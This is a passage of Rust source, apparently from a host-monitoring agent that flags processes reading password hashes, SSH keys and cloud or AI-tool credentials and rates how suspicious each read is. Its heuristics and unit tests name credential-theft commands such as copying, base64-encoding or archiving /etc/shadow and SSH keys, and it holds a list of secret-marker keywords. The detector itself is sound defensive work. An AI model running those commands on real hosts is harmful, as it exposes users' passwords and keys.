    let by = match r.above.first() {
        Some(a) if r.by.cmdline.is_empty() => a,
        _ => &r.by,
    };
    let words = || by.cmdline.split_whitespace().skip(1);
    let is = |n: &str| !n.is_empty() && words().any(|w| basename(w.trim_matches(['"', '\''])) == n);
    other.iter().any(|o| is(basename(o)))
        || files.iter().any(|f| {
            let own = f.path.parent().and_then(Path::file_name);
            let own = own.unwrap_or_default().to_string_lossy();
            f.kind == "hashes"
                && ["shadow", "opasswd", "master.passwd"]
                    .iter()
                    .any(|n| by.cmdline.contains(n))
                || is(&f.path.file_name().unwrap_or_default().to_string_lossy())
                || (own.starts_with('.') || own == "private")
                    && words().any(|w| w.split('/').any(|w| w == own))
        })
}

/// `cat` is often gone before its command line can be read: it was given what
/// it opened. (Without a parent it could be anybody's, also that of a security
/// check.) A `cp -a /etc` takes longer than that, and opens more than one.
fn given(r: &Reader, name: &str) -> bool {
    let one = matches!(name, "cp" | "install") && r.files.len() == 1;
    r.by.cmdline.is_empty() && !r.above.is_empty() && (GIVEN.contains(&name) || one)
}

/// Has it an option with one of these letters, or one of these long ones?
fn has(cmdline: &str, letters: &[char], long: &[&str]) -> bool {
    cmdline.split_whitespace().skip(1).any(|w| {
        long.contains(&w) || w.starts_with('-') && !w.starts_with("--") && w.contains(letters)
    })
}

/// Whole directories, as a backup and somebody who moves house do it.
fn copies_all(name: &str, by: &ProcInfo) -> bool {
    matches!(name, "cp" | "scp")
        && has(&by.cmdline, &['r', 'R', 'a'], &["--recursive", "--archive"])
}

/// Looks through directories, for something else than secrets. `named`: one of
/// the files is on the command line.
fn searches(name: &str, by: &ProcInfo, above: &[ProcInfo], named: bool) -> bool {
    let all = match name {
        "rg" | "ag" | "ack" | "rgrep" => true,
        "grep" | "egrep" | "fgrep" => has(
            &by.cmdline,
            &['r', 'R'],
            &["--recursive", "--dereference-recursive"],
        ),
        "diff" => has(&by.cmdline, &['r'], &["--recursive"]),
        _ => return false,
    };
    // (`find /etc -type f -exec grep word {} +`)
    let given = above.first().is_some_and(|a| {
        ["find", "xargs"].contains(&called(a).as_str()) && !a.cmdline.contains("shadow")
    });
    let c = by.cmdline.to_ascii_lowercase();
    let secrets = [
        "passw",
        "pwd",
        "secret",
        "token",
        "private key",
        "begin ",
        "apikey",
        "api_key",
        "api-key",
        "access_key",
        "access-key",
        "aws_",
        "akia",
        "credential",
        "$6$",
        "$y$",
        "bearer",
    ];
    // (`grep -r . /etc` shows all there is.)
    let words: Vec<&str> = c
        .split_whitespace()
        .skip(1)
        .filter(|w| !w.starts_with('-'))
        .collect();
    let finds_all = match words[..] {
        [] => true,
        [only] => only.starts_with('/'),
        [first, ..] => first.chars().filter(|c| c.is_alphanumeric()).count() < 2,
    };
    (all && !named || given)
        && (name == "diff" || !finds_all)
        && !secrets.iter().any(|s| c.contains(s))
}

/// Perl reads /etc/shadow whenever a script asks for a user's name or home
/// (`getpwnam`). So with Perl that alone means nothing.
fn only_asks_for_a_name(name: &str, runs: Runs, r: &Reader) -> bool {
    let cmdline = &r.by.cmdline;
    let asks = ["getpw", "getgr"].iter().any(|f| cmdline.contains(f));
    name.starts_with("perl")
        && !cmdline.contains("shadow")
        && match runs {
            Runs::Code(_) | Runs::Input => asks,
            // (What it was running could not be read any more.)
            Runs::Nothing => r.above.is_empty(),
            _ => true,
        }
}

// ---------------------------------------------------------- who started it

/// Started by a schedule, not by somebody at a terminal.
fn scheduled(above: &[ProcInfo]) -> bool {
    let list = &[
        "cron",
        "crond",
        "anacron",
        "run-parts",
        "atd",
        "fcron",
        "cronie",
    ];
    above.iter().any(|p| is_one_of(p, list, INSTALLED))
}

/// Who started this one, up to the first shell in which somebody can type, or
/// which was told to go for the password hashes: `apt-get` and others can be
/// made to start one.
fn by_itself<'a>(all: impl Iterator<Item = &'a ProcInfo>) -> impl Iterator<Item = &'a ProcInfo> {
    all.take_while(|p| {
        let name = called(p);
        let typed = match runs(&name, &p.cmdline) {
            Runs::Input => true,
            Runs::Code(_) => p.cmdline.contains("shadow"),
            _ => false,
        };
        !(shell(&name) && typed)
    })
}

/// The package manager, or its script, that this belongs to.
fn package_manager<'a>(all: impl Iterator<Item = &'a ProcInfo>) -> Option<String> {
    by_itself(all).find_map(|p| {
        let own = ["/var/lib/dpkg/info/", "/var/lib/dpkg/tmp.ci/"];
        if let Some(s) = script(p).filter(|s| lies_in(s, &own)) {
            return Some(basename(s).to_string());
        }
        is_one_of(p, PACKAGES, SYSTEM).then(|| called(p))
    })
}

/// The security check that this belongs to: `lynis`, or one of the scripts
/// that `tiger` keeps in a directory of its own.
fn audit<'a>(all: impl Iterator<Item = &'a ProcInfo>) -> Option<&'static str> {
    by_itself(all).find_map(|p| {
        let s = script(p).filter(|s| lies_in(s, SYSTEM))?;
        let part = |a: &&&str| s.split('/').any(|w| w.trim_end_matches(".sh") == **a);
        AUDITS.iter().find(part).copied()
    })
}

/// They start what they are told to.
const THROUGH: &[&str] = &[
    "sudo", "sudo-rs", "su", "doas", "runuser", "env", "nice", "ionice", "timeout", "time",
    "xargs", "find", "setsid", "nohup", "flock", "strace", "watch",
];
const SSH: &[&str] = &["sshd", "sshd-session", "dropbear"];
/// Below these somebody types.
const PEOPLE: &[&str] = &["login", "tmux", "screen", "telnetd", "in.telnetd"];

/// What had this program look at the file: a script, a service, or somebody
/// at a prompt. With `true` it is that session, and the next one is another.
pub fn starter(by: &ProcInfo, above: &[ProcInfo]) -> (String, bool) {
    let mut asked = String::new();
    for a in above {
        let name = called(a);
        if THROUGH.contains(&name.as_str()) {
            continue;
        }
        let session = format!("{}:{}", a.pid, a.start);
        match runs(&name, &a.cmdline) {
            Runs::Script(s) | Runs::Module(s) => {
                return (format!("{}{}", asked, without_numbers(s)), false)
            }
            Runs::Code(_) => {
                asked = format!("{} < ", clip(&without_numbers(&shown(&a.cmdline)), 200))
            }
            Runs::Input => {
                // What a shell runs in its first moments is in its start-up
                // files, and is the same every time. (In 1/100 s.)
                let age = by.start.checked_sub(a.start);
                return if a.start > 0 && age.is_some_and(|t| t < 200) {
                    (format!("{}start of {}", asked, name), false)
                } else {
                    (session, true)
                };
            }
            Runs::Nothing
                if [SSH, PEOPLE].iter().any(|l| l.contains(&name.as_str())) || shell(&name) =>
            {
                return (session, true)
            }
            Runs::Nothing => return (format!("{}{}", asked, without_numbers(&a.exe)), false),
        }
    }
    (asked, false)
}

// -------------------------------------------------------------- the reads

/// A scanner of the system, which shows nobody what it reads.
pub fn guards(p: &ProcInfo) -> bool {
    !p.exe.is_empty() && is_one_of(p, GUARDS, INSTALLED)
}

/// A program that lies where only root installs any.
pub fn of_the_system(p: &ProcInfo) -> bool {
    lies_in(&p.exe, SYSTEM)
}

/// Which of these files a program that shows, copies or packs files was given
/// by name: all there is to go by where the kernel does not tell of opens.
/// `dir`: the directory it runs in, asked for only where a name could be meant.
pub fn named(
    p: &ProcInfo,
    files: &[Arc<Watched>],
    dir: &dyn Fn() -> Option<String>,
) -> Vec<Arc<Watched>> {
    let name = called(p);
    let lists = [TAKES, SWEEPS, SHOWS];
    if !lists.iter().any(|l| l.contains(&name.as_str()))
        // These don't open what they are given.
        || matches!(name.as_str(), "ls" | "find" | "getent" | "mv" | "ln")
    {
        return Vec::new();
    }
    let words = p.cmdline.split_whitespace().skip(1);
    let words: Vec<&str> = words.map(|w| w.trim_matches(['"', '\''])).collect();
    let mut paths: BTreeSet<String> = words
        .iter()
        .filter_map(|w| w.find('/').map(|i| w[i..].to_string()))
        .collect();
    // (`cat config` in any directory is not the one in `~/.kube`.)
    let last = |w: &str| w.rsplit('/').next().unwrap_or("").to_string();
    let names: BTreeSet<_> = files
        .iter()
        .filter_map(|f| f.path.file_name()?.to_str())
        .collect();
    let near = |w: &&&str| !w.starts_with('/') && names.contains(last(w).as_str());
    let near: Vec<_> = words.iter().filter(near).collect();
    let dir = if near.is_empty() { None } else { dir() };
    if let Some(dir) = dir {
        let whole = |w: &&&str| names::path_of(&format!("{}/{}", dir, w));
        paths.extend(near.iter().filter_map(whole));
    }
    let given = |f: &&Arc<Watched>| f.path.to_str().is_some_and(|f| paths.contains(f));
    files.iter().filter(given).cloned().collect()
}

/// `/proc/<pid>/stat`, if its number has not gone to another process.
fn still_there(p: &ProcInfo) -> Option<String> {
    let stat = crate::util::read_lossy(format!("/proc/{}/stat", p.pid))?;
    let (_, _, start) = procs::parse_stat(&stat)?;
    (start == p.start).then_some(stat)
}

/// The directory a process runs in, or the one above it if it is gone already.
pub fn dir_of<'a>(all: impl IntoIterator<Item = &'a ProcInfo>) -> Option<String> {
    let there = |p: &&ProcInfo| still_there(p).is_some();
    let dir = |p: &ProcInfo| std::fs::read_link(format!("/proc/{}/cwd", p.pid)).ok();
    let dir = all.into_iter().take(2).filter(there).find_map(dir)?;
    dir.into_os_string().into_string().ok()
}

#[derive(Clone, Debug)]
pub struct Opened {
    pub file: Arc<Watched>,
    /// The name it was opened by, if that is another one.
    pub other: String,
    pub by: ProcInfo,
    pub at: Instant,
    /// Only to write to it? Not known if it was closed again at once.
    pub written: Option<bool>,
    /// How long ago it was changed.
    pub changed: Option<Duration>,
}

/// (process, start, program, name: `su` can become `cp`, and with busybox
/// the program stays the same.)
type Key = (u32, u64, String, String);

#[derive(Default)]
pub struct Secrets {
    finder: Finder,
    /// By process: what it opened, in the last minute.
    open: BTreeMap<Key, Reader>,
    /// What was reported for a session that may still be there.
    sessions: VecDeque<String>,
    held: Vec<(Opened, Option<Vec<ProcInfo>>)>,
    joined: joined::Joined,
}

struct Reader {
    by: ProcInfo,
    above: Vec<ProcInfo>,
    files: Vec<Arc<Watched>>,
    other: Vec<String>,
    last: Instant,
    /// Files that were there when it was judged.
    judged: usize,
    told: Option<(Severity, BTreeSet<&'static str>)>,
}

/// Is it to be reported again when it happens again?
#[derive(Debug, PartialEq)]
enum Again {
    Always,
    /// Not if all of these were seen before.
    Once(Vec<String>),
    /// The same, for as long as this session lasts.
    Session(Vec<String>),
}

impl Secrets {
    /// The files to watch now.
    pub fn look(
        &mut self,
        homes: &[PathBuf],
        places: &Places,
        decoys: &dyn Fn(&str) -> bool,
    ) -> Vec<Arc<Watched>> {
        self.finder.look(homes, places, decoys)
    }

    /// What was opened by programs that were not known yet: to be noted again,
    /// with who started them.
    pub fn held(&mut self) -> Vec<(Opened, Option<Vec<ProcInfo>>)> {
        std::mem::take(&mut self.held)
    }

    /// `above`: who started this process, as far as that is known.
    pub fn note(&mut self, o: Opened, above: impl FnOnce(&ProcInfo) -> Vec<ProcInfo>) {
        let above = |by: &ProcInfo| {
            let mut above = above(by);
            for a in &mut above {
                a.cmdline = clip(&a.cmdline, 1000);
            }
            above
        };
        // On a busy host the start of a program can be reported later than
        // what it opened.
        let most = if o.file.kind == "hashes" { 2 } else { 1 } * MAX_HELD;
        let unknown = o.by.exe.is_empty() && o.by.name.is_empty();
        if unknown && o.at.elapsed() < LATEST && self.held.len() < most {
            let above = above(&o.by);
            self.held.push((o, Some(above)));
            return;
        }
        let name = called(&o.by);
        // A new certificate is handed on by scripts, and `cat` can be gone
        // before anybody knows that it belongs to them.
        let new = |t: Duration| t < Duration::from_secs(600);
        let renewed = o.file.kind == "tls" && o.by.start == 0 && o.changed.is_some_and(new);
        if renewed || meant_for(&o.by, &o.file) || only_writes(&name, &o) {
            return;
        }
        let mut key = (o.by.pid, o.by.start, o.by.exe.clone(), name);
        // One that was gone in between is known by less than before.
        let first = (o.by.pid, 0, String::new(), String::new());
        let of_it = self.open.range(first..).take_while(|(k, _)| k.0 == key.0);
        let same = |k: &Key| (&k.2, &k.3) == (&key.2, &key.3) && (k.1 == 0 || key.1 == 0);
        if let Some((k, _)) = of_it.filter(|(k, _)| same(k)).last() {
            key = k.clone();
        }
        if !self.open.contains_key(&key) {
            self.make_room();
        }
        let r = self.open.entry(key).or_insert_with(|| Reader {
            above: above(&o.by),
            by: o.by.clone(),
            files: Vec::new(),
            other: Vec::new(),
            last: o.at,
            judged: 0,
            told: None,
        });
        if r.by.cmdline.is_empty() {
            r.by.cmdline = o.by.cmdline;
        }
        if r.by.start == 0 {
            r.by.start = o.by.start;
        }
        r.last = o.at;
        if r.files.len() < 200 && !r.files.contains(&o.file) {
            r.files.push(o.file);
        }
        if !o.other.is_empty() && r.other.len() < 5 && !r.other.contains(&o.other) {
            r.other.push(o.other);
        }
    }

    /// Nobody can push out what another user's processes did and nobody has
    /// looked at yet: first those go that were judged, then those of whoever
    /// has the most.
    fn make_room(&mut self) {
        if self.open.len() < MAX_READERS {
            return;
        }
        let mut old: Vec<(Instant, Key)> = Vec::new();
        let judged = |r: &Reader| r.judged == r.files.len();
        let all = self.open.iter();
        old.extend(
            all.filter(|(_, r)| judged(r))
                .map(|(k, r)| (r.last, k.clone())),
        );
        if old.is_empty() {
            let mut users: BTreeMap<&str, usize> = BTreeMap::new();
            for r in self.open.values() {
                *users.entry(&r.by.user).or_default() += 1;
            }
            let most = users.iter().max_by_key(|(_, n)| **n).map(|(u, _)| *u);
            let theirs = self.open.iter().filter(|(_, r)| Some(&*r.by.user) == most);
            old.extend(theirs.map(|(k, r)| (r.last, k.clone())));
        }
        old.sort();
        for (_, k) in old.iter().take(MAX_READERS / 10) {
            self.open.remove(k);
        }
    }

    /// A program has started that may show a file with secrets that only its
    /// name tells.
    pub fn started(
        &mut self,
        c: &procs::Captured,
        cfg: &Config,
        service: &dyn Fn(&ProcInfo) -> bool,
    ) {
        if !procs::allowed(&c.p, cfg) {
            self.joined.named(c, service);
        }
    }

    /// `service`: is this process a network service or an application?
    /// `first`: this is the first pass of the agent.
    pub fn judged(
        &mut self,
        cfg: &Config,
        now: Instant,
        memory: &mut Memory,
        service: &dyn Fn(&ProcInfo) -> bool,
        first: bool,
    ) -> Vec<Finding> {
        let mut out = Vec::new();
        for r in self.open.values_mut() {
            if r.files.len() == r.judged {
                continue;
            }
            r.judged = r.files.len();
            if procs::allowed(&r.by, cfg) {
                continue;
            }
            let Some((f, kinds, again)) = judge(r, &version_of) else {
                continue;
            };
            // More files are no news, unless it gets worse.
            let old = r.told.as_ref().is_some_and(|(severity, told)| {
                f.severity <= *severity && (told.contains("hashes") || !kinds.contains("hashes"))
            });
            let keys = |keys: Vec<String>, learn: &mut dyn FnMut(String) -> bool| {
                // (0.8.0 did not know the logins of AI tools: a job that it knew
                // is not new because of them.)
                let ai = |k: &String| k.ends_with("|ai");
                let only = keys.iter().all(ai);
                // (All of them, and not only up to the first new one.)
                let new = keys.into_iter().filter(|k| learn(k.clone()));
                new.filter(|k| only || !ai(k)).count() > 0
            };
            let sessions = &mut self.sessions;
            let new = match again {
                Again::Always => true,
                Again::Once(k) => keys(k, &mut |k| memory.readers.learn(k)),
                Again::Session(k) => keys(k, &mut |k| {
                    let new = !sessions.contains(&k);
                    if new {
                        if sessions.len() >= 500 {
                            sessions.pop_front();
                        }
                        sessions.push_back(k);
                    }
                    new
                }),
            };
            if f.severity > Severity::Low {
                if let (Some(who), script) = behind(&r.above, &r.by, service) {
                    let told = (kinds.len() >= 3).then_some(f.severity);
                    self.joined.note(who, r, (new, !script), told);
                }
            }
            if new && !old {
                r.told = Some((f.severity, kinds));
                out.push(f);
            }
        }
        out.extend(self.joined.judged(memory, now, first));
        self.open
            .retain(|_, r| now.duration_since(r.last) < Duration::from_secs(60));
        out
    }
}

/// `version`: which version of a program this is, if only root can change it.
fn judge(
    r: &Reader,
    version: &dyn Fn(&str) -> Option<String>,
) -> Option<(Finding, BTreeSet<&'static str>, Again)> {
    let (by, above) = (&r.by, &r.above[..]);
    let name = called(by);
    let is = |list: &[&str]| list.contains(&name.as_str());
    let (takes, shows) = (is(TAKES) || is(MANY), is(SHOWS));
    let backup = is_one_of(by, SWEEPS, INSTALLED);
    let sweeps = is(SWEEPS) || backup;
    let tool = takes || shows || sweeps;
    let runs = what_runs(&name, by, above);
    let inline = matches!(runs, Runs::Code(_) | Runs::Input) && !tool;
    // Nobody knows what this interpreter was running.
    let unknown = runs == Runs::Nothing && interprets(&name);

    let renewal = above.iter().any(renews_certificates);
    let mut odd: Vec<&Arc<Watched>> = r
        .files
        .iter()
        .filter(|f| !(meant_for(by, f) || f.kind == "tls" && renewal))
        .collect();
    odd.sort_by_key(|f| f.kind != "hashes");
    let kinds: BTreeSet<&'static str> = odd.iter().map(|f| f.kind).collect();
    let hashes = kinds.contains("hashes");
    // (An editor with an assistant in it reads its own login, and those for
    // the containers and clusters that it shows.)
    let counts = |k: &&&str| tool || inline || **k != "ai";
    let many = kinds.iter().filter(counts).count() >= 3;
    // Programs and scripts that people write use their own credentials.
    if odd.is_empty() || !hashes && !tool && !inline && !many {
        return None;
    }

    let named = given(r, &name) || names_one(r, &odd);
    let copies_all = copies_all(&name, by);
    let all = || std::iter::once(by).chain(above);
    // Debian's own daily copy to /var/backups.
    let own_backup = above
        .iter()
        .any(|p| p.cmdline.ends_with(" /etc/cron.daily/passwd"))
        || name == "cp" && by.cmdline.ends_with(" /var/backups/shadow.bak");
    // As kubeadm and others tell people to do.
    let for_kubectl = matches!(name.as_str(), "cp" | "install")
        && by.cmdline.ends_with("/.kube/config")
        && odd
            .iter()
            .all(|f| f.path.starts_with("/etc/kubernetes") || f.path.starts_with("/etc/rancher"));
    // (No package has a use for what lies in people's homes.)
    let systems = odd
        .iter()
        .all(|f| f.path.starts_with("/etc") || f.path.starts_with("/var"));
    let package = package_manager(all()).filter(|_| systems);
    let audit = audit(all());
    let low = if let Some(p) = package.or(audit.map(String::from)) {
        Some((p.clone(), format!("It belongs to {}, which installs or checks software: most likely that is all. It is reported once.", p)))
    } else if own_backup {
        Some((
            "backup".into(),
            "This is the system's own copy in /var/backups.".into(),
        ))
    } else if for_kubectl {
        Some((
            name.clone(),
            "This is how kubectl is set up for the administrator of a cluster.".into(),
        ))
    } else if hashes && kinds.len() == 1 && only_asks_for_a_name(&name, runs, r) {
        Some((
            title(&name, runs),
            "Perl opens this file whenever a script asks for a user's name or home: most likely that is all. It is reported once.".into(),
        ))
    } else if hashes && name == "git" && kinds.len() < 3 && !named && lies_in(&by.exe, SYSTEM) {
        Some((
            name.clone(),
            "Some keep a history of /etc with it, as etckeeper does. Whoever can read that history has the password hashes too. It is reported once.".into(),
        ))
    } else if searches(&name, by, above, named) {
        Some((
            name.clone(),
            "It went through whole directories and looked for something else, by its command line. It is reported once.".into(),
        ))
    } else {
        None
    };

    let severity = if low.is_some() {
        Severity::Low
    } else if takes && hashes && named || many && !takes && !shows && !backup {
        Severity::High
    } else {
        Severity::Medium
    };
    let what = title(&name, runs);

    let by_kind = |who: &str| -> Vec<String> {
        let one = |k: &&str| format!("{}|{}|{}", who, by.user, k);
        kinds.iter().map(one).collect()
    };
    let by_file = || {
        let (from, session) = starter(by, above);
        // (An editor is what somebody keeps such a file up to date with.)
        let (from, session) = if is(EDITORS) {
            (String::new(), false)
        } else {
            (from, session)
        };
        let keys = odd.iter().take(20).map(|f| {
            let path = f.path.to_string_lossy();
            // (A renewed certificate has a new number.)
            let path = if f.kind == "tls" {
                without_numbers(&path)
            } else {
                path.into_owned()
            };
            format!("{}|{}|{}|{}", what, by.user, path, from)
        });
        let keys = keys.collect();
        if session {
            Again::Session(keys)
        } else {
            Again::Once(keys)
        }
    };
    let again = if let Some((who, _)) = &low {
        Again::Once(by_kind(&format!("low {}", without_numbers(who))))
    } else if scheduled(above) {
        Again::Once(by_kind(&format!("{} < {}", what, starter(by, above).0)))
    } else if inline || (takes || shows) && hashes && named {
        Again::Always
    } else if (sweeps || copies_all) && !named {
        Again::Once(by_kind(&without_numbers(&what)))
    } else if (tool || unknown) && severity < Severity::High {
        by_file()
    } else if severity == Severity::High {
        // What a backup or a deployment does every time. Known is this
        // program, and not what somebody puts in its place.
        let known =
            runs == Runs::Nothing && !shell(&name) && !by.user.starts_with("container-uid:");
        let same = if known { version(&by.exe) } else { None };
        same.map_or(Again::Always, |v| {
            let mut keys = by_kind(&format!("{} {}", by.exe, v));
            keys.push(format!("{} {}|{}|high", by.exe, v, by.user));
            // (It may be seen with only some of them the next time.)
            keys.extend(by_kind(&without_numbers(&by.exe)));
            Again::Once(keys)
        })
    } else {
        Again::Once(by_kind(&match runs {
            Runs::Script(s) | Runs::Module(s) => format!("{} {}", name, without_numbers(s)),
            _ if by.exe.is_empty() => name.clone(),
            _ => without_numbers(&by.exe),
        }))
    };

    let list = odd
        .iter()
        .map(|f| f.path.display().to_string())
        .collect::<Vec<_>>()
        .join(", ");
    let holds = if hashes {
        "password hashes"
    } else if odd.len() == 1 {
        "a private key or credentials"
    } else {
        "private keys or credentials"
    };
    let why = if let Some((_, why)) = low {
        why
    } else if (backup || copies_all) && !named {
        "A backup does this, so it is reported once. If it is none of yours, somebody has a copy of all of them now: replace them.".into()
    } else if many && !sweeps {
        "One program that reads several kinds of them in a row is how malware collects everything it can use elsewhere. If nobody here started it, replace all of them.".into()
    } else if hashes {
        "Whoever has the hashes can try passwords on another machine, unnoticed. Programs that check passwords read this file too, but not this one. If nobody here did this, change the passwords.".into()
    } else {
        "They open other machines and accounts. The programs they are made for read them without being reported. If nobody here did this, replace them.".into()
    };
    let shown = shown(&by.cmdline);
    let mut f = procs::base(
        RULE,
        severity,
        format!("{} read {}: {}", what, holds, clip(&list, 200)),
        by,
    )
    .key(format!("{}|{}|{}", what, by.user, clip(&list, 300)))
    .detail(format!(
        "'{}' opened {}. {}",
        clip(if shown.is_empty() { &what } else { &shown }, 300),
        clip(&list, 500),
        why
    ))
    .ev("files", clip(&list, 1000))
    .ev(
        "started_by",
        above
            .first()
            .map(|a| clip(&a.cmdline, 300))
            .unwrap_or_default(),
    );
    if !r.other.is_empty() {
        f = f.ev("opened_as", clip(&r.other.join(", "), 500));
    }
    Some((f, kinds, again))
}

/// What it is called in a finding: `python3 deploy.py`, `python3 -c`.
fn title(name: &str, runs: Runs) -> String {
    let short = match interprets(name) {
        true => name.split('.').next().unwrap_or(name),
        false => name,
    };
    match runs {
        _ if name.is_empty() => "A program that was gone at once".into(),
        Runs::Nothing => name.into(),
        Runs::Code(o) => format!("{} {}", short, o),
        Runs::Input if shell(name) => name.into(),
        Runs::Input => format!("{} with code from its input", short),
        Runs::Script(s) => format!("{} {}", name, basename(s)),
        Runs::Module(m) => format!("{} -m {}", name, m),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::detect::extended::anything;

    pub(super) fn by(cmdline: &str, exe: &str) -> ProcInfo {
        ProcInfo {
            pid: 10,
            ppid: 9,
            start: 5000,
            name: basename(exe).chars().take(15).collect(),
            exe: exe.into(),
            cmdline: cmdline.into(),
            user: "root".into(),
            ..Default::default()
        }
    }

    pub(super) fn file(path: &str) -> Arc<Watched> {
        let kind = if HASHES.contains(&path) {
            "hashes"
        } else if path.starts_with("/etc/ssl") || path.starts_with("/etc/letsencrypt") {
            "tls"
        } else {
            let known = IN_HOMES.iter().find(|(f, _)| Path::new(path).ends_with(f));
            known.map_or("key", |(_, k)| k)
        };
        let id = (1, path.bytes().map(u64::from).sum());
        Arc::new(Watched {
            path: path.into(),
            real: path.into(),
            id,
            kind,
        })
    }

    fn reader(by: ProcInfo, above: &[ProcInfo], files: &[&str]) -> Reader {
        Reader {
            by,
            above: above.to_vec(),
            files: files.iter().map(|f| file(f)).collect(),
            other: Vec::new(),
            last: Instant::now(),
            judged: 0,
            told: None,
        }
    }

    pub(super) fn opened(by: ProcInfo, path: &str) -> Opened {
        Opened {
            file: file(path),
            other: String::new(),
            by,
            at: Instant::now(),
            written: None,
            changed: None,
        }
    }

    /// (`None` also for what is left out before it is judged)
    fn under(cmdline: &str, exe: &str, above: &[ProcInfo], files: &[&str]) -> Option<Finding> {
        judge(&reader(by(cmdline, exe), above, files), &|_| None).map(|(f, _, _)| f)
    }

    fn rated(cmdline: &str, exe: &str, files: &[&str]) -> Option<Severity> {
        under(cmdline, exe, &[], files).map(|f| f.severity)
    }

    const HIGH: Option<Severity> = Some(Severity::High);
    const MEDIUM: Option<Severity> = Some(Severity::Medium);
    const LOW: Option<Severity> = Some(Severity::Low);
    const KEY: &str = "/home/ann/.ssh/id_ed25519";
    const AWS: &str = "/home/ann/.aws/credentials";
    const KUBE: &str = "/home/ann/.kube/config";
    const TLS: &str = "/etc/ssl/private/www.key";
    const AI: &str = "/home/ann/.claude/.credentials.json";

    #[test]
    fn told_by_the_command_line_alone() {
        let files: Vec<_> = ["/etc/shadow", "/root/.ssh/id_ed25519"].map(file).into();
        let n = |cmd: &str, exe: &str| named(&by(cmd, exe), &files, &|| None).len();
        assert_eq!(n("cp /etc/shadow /root/.s", "/bin/cp"), 1);
        assert_eq!(n("dd if=/etc/shadow of=/root/.s", "/bin/dd"), 1);
        assert_eq!(
            n(
                "tar cf /x.tar /etc/shadow /root/.ssh/id_ed25519",
                "/bin/tar"
            ),
            2
        );
        assert_eq!(n("ls -l /etc/shadow", "/bin/ls"), 0);
        assert_eq!(n("chmod 600 /etc/shadow", "/bin/chmod"), 0);
        assert_eq!(n("cp /etc/shadow.rpmsave /root", "/bin/cp"), 0);
        assert_eq!(
            n("ssh -i /root/.ssh/id_ed25519 192.0.2.1", "/usr/bin/ssh"),
            0
        );
    }

    #[test]
    fn told_by_a_relative_name() {
        let files: Vec<_> = [AWS, KUBE].map(file).into();
        let n = |cmd: &str, dir: Option<&str>| {
            let exe = format!("/bin/{}", cmd.split(' ').next().unwrap());
            let found = named(&by(cmd, &exe), &files, &|| dir.map(String::from));
            found.iter().map(|f| f.kind).collect::<Vec<_>>().join(" ")
        };
        for (cmd, dir) in [
            ("cat credentials", "/home/ann/.aws"),
            ("cat ./credentials", "/home/ann/.aws"),
            ("cat .aws/credentials", "/home/ann"),
            ("cat ../.aws/credentials", "/home/ann/.kube"),
            ("cp -r .aws/credentials /tmp/x", "/home/ann"),
        ] {
            assert_eq!(n(cmd, Some(dir)), "aws", "{}", cmd);
        }
        for (cmd, dir) in [
            ("cat credentials", Some("/srv/x")),
            ("cat config", Some("/home/ann/.aws")),
            ("cat credentials", None),
            ("ls credentials", Some("/home/ann/.aws")),
        ] {
            assert_eq!(n(cmd, dir), "", "{}", cmd);
        }
        assert_eq!(
            n("cat config credentials", Some("/home/ann/.kube")),
            "kubernetes"
        );
        // Not asked for where nothing could be meant.
        let p = by("cat notes.txt", "/bin/cat");
        assert!(named(&p, &files, &|| unreachable!()).is_empty());
    }

    #[test]
    fn what_an_interpreter_runs() {
        use Runs::*;
        for (name, cmd, want) in [
            ("python3.13", "python3 -c import os", Code("-c")),
            ("python3.13", "python3 -Ic import os", Code("-Ic")),
            ("python3.13", "python3 -W ignore -c x", Code("-c")),
            ("python3.13", "python3 -", Input),
            ("python3.13", "/usr/bin/python3", Input),
            (
                "python3.13",
                "python3 -u /srv/a.py -c x",
                Script("/srv/a.py"),
            ),
            (
                "python3.13",
                "python3 -m http.server",
                Module("http.server"),
            ),
            ("python3.13", "gunicorn: master [app]", Script("master")),
            ("python3.13", "supervisord", Script("supervisord")),
            ("python3.13", "/usr/sbin/sshd", Script("sshd")),
            (
                "platform-python3.6",
                "/usr/libexec/platform-python /usr/bin/dnf install x",
                Script("/usr/bin/dnf"),
            ),
            ("perl", "perl -ne print /etc/shadow", Code("-ne")),
            ("perl", "perl -lane print", Code("-lane")),
            ("perl", "perl -pi.bak -e s/a/b/ f", Code("-e")),
            ("perl", "perl -MJSON -0777 -ne 1", Code("-ne")),
            (
                "perl",
                "/usr/bin/perl -w /usr/sbin/adduser x",
                Script("/usr/sbin/adduser"),
            ),
            ("ruby", "ruby -rjson -e puts", Code("-e")),
            ("php8.4", "php -d a=b -r readfile(1);", Code("-r")),
            ("php8.4", "php artisan migrate", Script("artisan")),
            ("php-fpm8.4", "php-fpm: pool www", Nothing),
            ("node", "node --eval 1", Code("--eval")),
            (
                "node",
                "node --require x.js /usr/bin/npm i",
                Script("/usr/bin/npm"),
            ),
            ("node_exporter", "node_exporter -e x", Nothing),
            ("bash", "bash -euo pipefail -c true", Code("-c")),
            ("bash", "-bash", Input),
            ("bash", "bash -s x", Input),
            ("bash", "bash /srv/a.sh -c", Script("/srv/a.sh")),
            ("sh", "/bin/busybox sh -c true", Code("-c")),
            ("cat", "cat -e x", Nothing),
            ("python3.13", "", Nothing),
        ] {
            assert_eq!(runs(name, cmd), want, "{}", cmd);
        }
    }

    #[test]
    fn who_reads_password_hashes() {
        let shadow = |cmd: &str, exe: &str| rated(cmd, exe, &["/etc/shadow"]);
        assert_eq!(shadow("cp /etc/shadow /root/.s", "/usr/bin/cp"), HIGH);
        assert_eq!(shadow("cp /etc/shadow /root/.s", "/usr/bin/gnucp"), HIGH);
        assert_eq!(shadow("base64 -w0 /etc/shadow", "/usr/bin/base64"), HIGH);
        assert_eq!(shadow("dd if=/etc/shadow of=/tmp/x", "/usr/bin/dd"), HIGH);
        assert_eq!(
            shadow("", "/usr/bin/cp"),
            MEDIUM,
            "gone before it could be read"
        );
        assert_eq!(
            shadow("", "/bin/busybox"),
            MEDIUM,
            "and nobody knows what as"
        );
        assert_eq!(
            shadow(
                "coreutils --coreutils-prog-shebang=cp /usr/bin/cp /etc/shadow x",
                "/usr/bin/coreutils"
            ),
            HIGH
        );
        for (above, exe, want) in [
            ("sudo -u www-data cp /etc/shadow x", "/usr/bin/cp", HIGH),
            ("sudo -s", "/usr/bin/cp", HIGH),
            ("sudo -s", "/usr/bin/cat", HIGH),
            ("sudo -s", "/usr/bin/curl", MEDIUM),
        ] {
            let sudo = by(above, "/usr/bin/sudo");
            let f = under("", exe, &[sudo], &["/etc/shadow"]);
            assert_eq!(f.map(|f| f.severity), want, "{}", above);
        }
        let sudo = by("sudo -s", "/usr/bin/sudo");
        let all = &["/etc/gshadow", "/etc/shadow"];
